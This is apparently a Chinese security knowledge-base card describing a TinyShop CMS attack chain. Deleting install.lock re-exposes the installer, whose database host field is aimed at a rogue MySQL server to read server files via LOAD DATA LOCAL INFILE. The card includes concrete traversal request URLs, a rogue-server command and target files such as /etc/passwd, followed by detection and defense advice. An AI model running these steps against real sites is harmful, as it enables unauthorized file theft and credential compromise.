---
id: web-generic-sqli-tinyshop-reinstall-dbhost-rogue-mysql-localfile-read
title: 删 install.lock 重装 + 安装向导数据库地址可控：填攻击者恶意 MySQL 服务端，LOAD DATA LOCAL INFILE 读取 Web 服务器文件（/etc/services 等）
type: scenario
domain: web
path: web/generic/sqli
technique: cms-reinstall-dbhost-controlled-rogue-mysql-localfile-read
tags:
- php
- mysql
- local-infile
- rogue-server
- file-read
- cms
- install-lock
- reinstall
- tinyshop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:52:11+08:00'
  notes: 已对照原文与图14-15核对：删 install.lock 后重装向导数据库地址可控、rogue_mysql_server.py 经 LOAD DATA LOCAL INFILE 回读 macOS /etc/services 属实；与 db-endpoint-controllable-rogue-mysql-source-read-udf 卡（应用内查询+UDF）入口与链不同，dedup related 0.913 理由成立；无 CVE/版本；未执行 PoC。
url: /docs/web/generic/sqli/web-generic-sqli-tinyshop-reinstall-dbhost-rogue-mysql-localfile-read/
draft: false
kb_aliases:
- 删 install.lock 重装读文件
- 安装向导数据库地址可控
- rogue MySQL 读服务器文件
- LOAD DATA LOCAL INFILE 读客户端文件
- TinyShop 重装任意文件读取
- 恶意 MySQL 服务端读文件
---

## 一句话结论

删除 `install.lock`（原文经后台任意文件删除）后 TinyShop 重新暴露安装向导，安装表单的「数据库地址/端口/账户」完全由提交者填写；把数据库地址指向攻击者控制的恶意 MySQL 服务端，服务端在握手后下发 `LOAD DATA LOCAL INFILE '<任意路径>'`，PHP 的 MySQL 客户端在允许 local_infile 时会把 Web 服务器本地文件内容回传给恶意服务端——原文借此读取到服务器的 `/etc/services`。

## 原理

- **重装入口**：TinyShop 等 CMS 用 `install/install.lock`（安装锁）标记“已安装”，无锁时访问站点跳转安装向导（许可协议 → 检查环境 → 创建数据库 → 安装完成）。
- **数据库地址可控**：安装向导的数据库配置表单（数据库地址、端口、数据库名称、账户、密码、表前缀）接受任意值并用于建立 MySQL 连接（「检测连接」按钮即可触发连接）；攻击者把“数据库服务器”填成自己的机器。
- **MySQL 协议反向读文件**：`LOAD DATA LOCAL INFILE '<path>'` 是服务端主动向客户端发起的请求（协议包首字节 0xFB），本意是把客户端本地文件导入服务端；客户端驱动在允许 local_infile 时（旧版 PHP mysqli / libmysql 默认允许，`mysqli.allow_local_infile` 默认开启；PDO 需 `MYSQL_ATTR_LOCAL_INFILE`）收到请求后会把指定路径的文件内容上传。
- 方向与“`LOAD DATA INFILE` 读数据库服务器文件”相反：攻击者自己就是服务端，可以点名任何路径并直接收到文件内容；此处 MySQL 服务端的 `local_infile` 开关无关，只看客户端驱动是否允许。
- 原文验证：删锁后站点出现安装向导（截图里「数据库连接失败，请核实地址、账户与密码信息」后填写外部地址并「数据库连接正确」）；在 macOS 上用 `rogue_mysql_server.py` 起恶意服务端，收到客户端回传的 `/etc/services`（截图为 Result 日志里成片的 macOS 服务表条目）。

## 触发条件

- 能删除或绕过 `install.lock`（任意文件删除漏洞、安装锁判定缺陷、安装目录残留等）；
- 安装向导可未授权访问，且重装流程允许提交任意的数据库主机/端口（无需白名单或限本地）；
- 目标 PHP 数据库客户端允许本地文件读取（mysqli.allow_local_infile / libmysql 默认、或 PDO 开启 LOCAL_INFILE）；
- 目标能连到攻击者的 MySQL 端口（出网可达）。

## 利用步骤

1. 删除 `install/install.lock`（原文用后台任意文件删除：`con=plugin&act=uninstall_widget&widget=../../install` 或 `con=admin&act=back_del&back=../../install/install.lock`）。
2. 访问站点，确认安装向导重新出现。
3. 在攻击者机器启动恶意 MySQL 服务端（原文用 `python2 rogue_mysql_server.py`），配置要读取的文件路径（如 `/etc/services`、`/etc/passwd`、站点 `config` 目录下的数据库配置文件）。
4. 在安装向导的数据库地址/端口字段填攻击者的 IP:3306，库名/账号/密码随意，点「检测连接」。
5. 恶意服务端在握手完成后下发 `LOAD DATA LOCAL INFILE '<path>'`（0xFB 包），客户端回传本地文件内容，服务端日志打印结果。
6. 用读到的源码/配置继续获取数据库密码、密钥等；或读运维文件辅助下一步。

## PoC

```text
# 1) 删安装锁（以 TinyShop 后台任意文件删除为例）
GET /tinyshop/index.php?con=plugin&act=uninstall_widget&widget=../../install HTTP/1.1

# 2) 访问站点 → 进入安装向导「创建数据库」步骤，填写：
#    数据库地址 = <攻击者IP>   端口 = 3306   其余随意
# 3) 攻击者侧：
python2 rogue_mysql_server.py
#   服务端握手后发送 0xFB "LOAD DATA LOCAL INFILE '/etc/services'"
#   日志输出 Result: '<客户端回传的 /etc/services 内容>'
```

原文截图确认读到 macOS 的 `/etc/services`（含 `_netbios`、`_krb_kdc` 等条目）。

## 变体与关联

- 变体：读取路径可换成 `/etc/passwd`、`/proc/self/environ`、站点数据库配置文件/源码；只点「检测连接」即可触发，无需走完安装。
- 变体：不止 CMS 安装向导，任何「用户可填数据库地址并连接」的入口（报修面板、数据库管理工具、同步配置）都是同一原语。
- 关联：[[web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf]]（同属恶意 MySQL 服务端 LOAD DATA LOCAL INFILE 原语，那条链是应用内查询工具 + 读源码拿密码 + UDF）；[[web-generic-sqli-mysql-load-data-infile-file-read]]（LOAD DATA 工作原理）；[[web-php-tinyshop-admin-back-del-uninstall-widget-arbitrary-file-delete]]（本条删 install.lock 的入口）；[[web-php-rce-catfishcms-reinstall-database-name-eval-database-php-injection]]（重装向导的另一种利用）。
- 边界：客户端禁用 local_infile（PDO 未设 `MYSQL_ATTR_LOCAL_INFILE`、或 `mysqli.allow_local_infile=0`/新版本默认限制）时读不到；目标无法出网连到攻击者端口、或安装向导强制先校验环境/写死本地数据库主机时失效。

## 检测与防御

- 检测：`install.lock` 被删/安装向导异常暴露；安装期间出现指向外部 IP:3306 的出站连接；PHP 日志中出现异常的 `LOAD DATA LOCAL INFILE` 语句。
- 防御：安装完成后移除或隔离安装目录、安装锁放 Web 根外且不可写；安装向导禁止自定义数据库主机（仅本地）或强制白名单；PHP 关闭 `mysqli.allow_local_infile`、PDO 不启用 LOCAL INFILE（升级到默认安全的客户端）；限制服务器出站 3306；修复任意文件删除/安装锁判定缺陷。
